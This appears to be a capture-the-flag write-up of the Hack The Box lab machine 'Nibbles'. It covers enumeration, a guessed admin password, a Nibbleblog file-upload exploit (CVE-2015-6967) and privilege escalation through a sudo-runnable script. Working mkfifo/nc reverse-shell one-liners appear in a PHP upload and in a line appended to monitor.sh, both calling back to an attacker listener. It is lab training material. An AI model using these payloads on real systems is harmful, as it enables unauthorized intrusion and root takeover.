# NIBBLES

Let's map the hostname to the IP

![echo "10.129.96.84 nibbles.htb" | sudo tee -a /etc/hosts](./immagini/1-host.png)

With an nmap scan we find 2 open ports, 22 and 80

![nmap -sV nibbles.htb -oN scan.nmap](./immagini/2-scan.png)

In the HTML code of the web page we find a directory in the comments; browsing to it we find a page, but there is nothing interesting

![http://nibbles.htb/](./immagini/3-dir-web.png)

We try enumeration and find several directories and files

![gobuster dir -u http://nibbles.htb/nibbleblog/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-small-directories.txt](./immagini/4-dir-enum.png)

Inside the file content/private/users.xml we see that the user admin exists, but the password isn't written there

![http://nibbles.htb/nibbleblog/content/private/users.xml](./immagini/5-admin-user.png)

In the README file we find Nibbleblog version 4.0.3. This version is vulnerable to CVE-2015-6967, which lets an admin, thanks to the My Image plugin, run arbitrary commands on the machine by uploading a file with an executable extension, in our case php, since the site is written in this language

![http://nibbles.htb/nibbleblog/README](./immagini/4-nibbleblog-version.png)

On the /nibbleblog/admin.php page we can try to log in as the admin user, using the most common passwords, such as admin, password and nibbles. We see that the last one is correct and we can log in as the admin user

![http://nibbles.htb/nibbleblog/admin.php](./immagini/6-admin-cred.png)\
![](./immagini/6-admin-dashboard.png)

Once logged in, we see that inside 'Plugins' we can upload a file, precisely with My Image: we create a php file with a reverse shell and upload it

![echo "<?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.81 7000 >/tmp/f'); ?>" > image.php](./immagini/7-rev-shell.png)\
![http://nibbles.htb/nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image](./immagini/7-upload-image.png)

Searching through the directories we find our php file inside /content/private/plugins/my_image/; we start the listener and open the file to get the reverse shell

![nc -lvnp 7000](./immagini/8-shell.png)

Once we have the shell, we are in as the user nibbler and can get the first flag

![](./immagini/9-user-flag.png)

We look for which commands we can run with sudo and see the file monitor.sh, which is inside a .zip file in our home; let's extract it

![](./immagini/10-privileges.png)

Now we write a reverse shell into the file, as we did before, and run monitor.sh with sudo

![echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.81 8000 >/tmp/f' | tee -a monitor.sh](./immagini/11-root-shell.png)

Opening a listener, we get a shell as root and can get the last flag

![nc -lvnp 8000](./immagini/12-root-flag.png)
